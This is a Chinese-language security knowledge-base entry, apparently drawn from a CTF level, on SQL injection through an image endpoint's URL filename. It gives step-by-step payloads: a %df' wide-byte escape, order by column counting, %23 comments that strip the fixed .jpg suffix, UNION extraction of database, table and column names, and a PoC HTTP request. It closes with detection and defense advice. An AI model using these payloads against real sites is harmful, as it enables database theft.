---
id: web-generic-sqli-image-path-filename-wide-byte-injection
title: 静态资源/图片接口的 URL 文件名 SQL 注入：%df' 宽字节闭合，%23 注释固定扩展名后 UNION 取数
type: scenario
domain: web
path: web/generic/sqli
technique: sqli-path-filename-wide-byte
aliases:
- 图片文件名注入
- URL 路径注入
- 文件名宽字节注入
- dog1%df'.jpg
- 后缀注释注入
- 静态资源注入
tags:
- sqli
- path-injection
- wide-byte
- gbk
- union
- mysql
- no-echo
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V773
  verified_at: '2026-11-14T17:35:54+08:00'
  notes: 已对照原文核对：关卡5 的 /images/ 路径文件名注入点、dog1%df' 宽字节报错、order by 4 定列、%23 注释固定 .jpg 后缀、UNION 取 mydbs/article,pic/id,picname,data,text 及 picname 值再访问文件取 flag 均与原文一致。未复现实测。
---

## 一句话结论

当图片/资源接口把 URL 路径里的文件名（如 `/images/<name>`）直接拼进 `picname='<name>'` 之类的 SQL 字面量时，文件名就是注入点；存在转义时用 `%df'` 宽字节逃逸，输入后面会跟着固定的 `.jpg` 与收尾单引号，需在 URL 中用 `%23`（`#`）注释掉这段后缀，之后可用 UNION 逐库表取数，无文本回显时结果仍出现在资源响应体中。

## 原理

- 常见实现：路由为 `/images/:filename` 的资源处理器按文件名查库（取图片二进制、元信息或做存在性校验），语句形如 `select ... from pic where picname='<filename>'`。用户控制的是完整的路径末段，与会话、查询参数无关，容易漏做参数化。
- 转义场景：若 `'` 被 `addslashes` 转义且连接字符集为 GBK，提交 `%df'` 会得到字节 `df 5c 27`，`df 5c` 被当作一个 GBK 汉字吞掉反斜杠，单引号逃逸（宽的字节注入原理）。
- 后缀问题：应用把用户输入连同固定扩展名一起拼进 SQL，实际形态是 `picname='dog1<注入>.jpg'`。payload 结束在 `.jpg` 之前，收尾的 `.jpg'` 会造成语法错误；用 MySQL 的 `#` 注释掉它即可。URL 中 `#` 会被当作 fragment 分隔符，必须写成 `%23`，且把 `.jpg` 放在 `%23` 之后（如 `...%23.jpg`），路径仍以图片结尾，路由/静态规则照常匹配。
- 无回显：响应体是图片数据，常规文本回显不存在；但 UNION 查询列会替换/混入返回的资源内容，用 Burp 查看原始响应体即可读到 `database()`、表名等值，等价于有回显 UNION。
- 二级收益：库里常存资源文件名/对象键（本例 `pic` 表的 `picname`），拖出的值本身就是另一个可访问的资源路径，直接 GET 该文件名即可拿到文件内容（article 中 flag 就以文件名形式存库，访问 `/images/<拖出的文件名>` 得到 flag 图片）。

## 触发条件

- 资源/图片/下载接口用 URL 路径文件名查询数据库，文件名被字符串拼接进 SQL。
- 单引号被字节级转义、数据库连接为 GBK/GB2312 等双字节字符集（否则直接 `'` 闭合即可，跳过 %df）。
- 应用把固定扩展名或其它后缀拼接在用户输入之后，需要注释收尾；且数据库为 MySQL（`#`）或可用其它注释符。
- UNION 列数与结果集匹配，查询结果反映在响应体或资源内容中可以观察到。

## 利用步骤

1. 访问正常资源 `/images/dog1.jpg`，确认路径形态与响应（图片字节），用 Burp 抓包便于查看原始响应。
2. 探测注入：请求 `/images/dog1%df'.jpg`，若出现 SQL 报错或异常响应，说明文件名进入 SQL 且存在宽字节逃逸空间。
3. 定列数：`/images/dog1%df%27 order by 4 %23.jpg`，逐增到报错，确定 4 列。
4. 找显示位：`/images/dog1%df%27 union select 1,2,3,4%23.jpg`，观察响应体中哪个数字被渲染/替换，本例为第 3 列。
5. 逐层取数：把 `database()`、`information_schema.tables`、`information_schema.columns`（表名可用 `0x` 十六进制绕过引号过滤）放进显示位。
6. 取资源表：`union select 1,2,(select picname from pic limit 2,1),4 %23.jpg`，得到 flag 文件名。
7. 直接访问 `/images/<flag 文件名>` 取回 flag 资源。

## PoC

```http
GET /images/dog1%df%27%20union%20select%201%2C2%2C(select%20database())%2C4%20%23.jpg HTTP/1.1
Host: target.example.com
```

解码后的注入文件名：

```text
dog1<0xdf>' union select 1,2,(select database()),4 #.jpg
```

实际 SQL（示意）：

```sql
select ... from pic where picname='dog1運' union select 1,2,(select database()),4 #.jpg'
```

`#` 注释掉固定的 `.jpg'` 尾部；第 3 列的值出现在图片响应体中，返回库名（本例 `mydbs`）。

原文实测：`%df'` 报错确认注入，`order by 4` 定 4 列，UNION 依次取出库 `mydbs`、表 `article/pic`、列 `id/picname/data/text` 与 `picname` 值，访问该文件名得到 flag。

## 变体与关联

- 无转义时直接用 `'` 闭合，不需要 `%df`；字符集为 UTF-8 时宽字节不成立。
- 注释符变体：`%23`（`#`）、`-- `（注意尾部空格会被 URL 规范处理，可写 `--%20`）、`/*`；若固定后缀在路由层剥离、SQL 中不存在，则无需注释。
- 关联：[[web-generic-sqli-gbk-wide-byte-escape-bypass]]（宽字节逃逸本身）、[[web-generic-sqli-gbk-wide-byte-ctf-ezsql]]（同技术的参数注入变体）、[[web-generic-sqli-path-userid-arithmetic-expression]]（另一种路径段注入点）。
- 关联：文件名/对象键入库、拖库值再作为资源路径访问的二阶段模式，也可出现在对象存储、附件下载、头像处理等接口。

## 检测与防御

- 检测：资源 URL 中出现 `%df%27`、`order by`、`union select`、`%23`、`%27` 等序列；相同资源路径高频变形请求；图片接口返回异常大小或内容混入文本。
- 防御：文件名只做白名单字符（字母数字、点、短横线）与长度校验，拒绝引号、百分号解码后的非预期字节；按文件名查库使用参数化/预编译。
- 防御：路径与固定后缀由服务端生成或规范化后再查询；连接字符集统一 UTF-8 并使用字符集感知的转义或完全参数化；关闭 SQL 错误回显。
- 防御：资源响应统一二进制输出，异常查询不返回库内容；对图片/下载接口做异常响应监控。
